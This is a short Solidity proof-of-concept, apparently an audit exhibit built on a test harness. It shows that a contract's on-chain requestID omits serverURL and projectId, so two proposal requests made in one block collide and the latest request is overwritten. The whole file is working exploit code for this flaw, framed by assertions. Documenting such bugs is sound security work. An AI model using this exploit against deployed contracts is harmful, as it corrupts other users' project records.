// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L11b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("broken_invariant", 1);

        address attacker = address(0xBEEF);
        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");
        string memory rec = "eyJ0eXBlIjoiREEifQ==";
        string memory url1 = "https://server-a.example";
        string memory url2 = "https://server-b.example";

        // The EIP712 digest DOES commit to serverURL and projectId ...
        bytes32 d1 = blueprint.getRequestProposalDigest(p1, rec, url1);
        bytes32 d2 = blueprint.getRequestProposalDigest(p2, rec, url2);
        assertTrue(d1 != d2, "digests must differ (serverURL/projectId committed)");

        // ... but the onchain requestID salt omits both, so two distinct
        // proposal requests in the same block collide.
        vm.startPrank(attacker);
        bytes32 id1 = blueprint.createProjectIDAndProposalRequest(p1, rec, url1);
        bytes32 id2 = blueprint.createProjectIDAndProposalRequest(p2, rec, url2);
        vm.stopPrank();

        assertEq(id1, id2, "requestID collision despite different serverURL/projectId");
        assertEq(blueprint.getLatestProposalRequestID(attacker), id2, "latest request overwritten");

        (, bytes32 req1,) = blueprint.getProjectInfo(p1);
        (, bytes32 req2,) = blueprint.getProjectInfo(p2);
        assertEq(req1, id1, "project one request mismatch");
        assertEq(req2, id2, "project two request mismatch");
        assertEq(req1, req2, "projects share colliding requestID");
    }
}

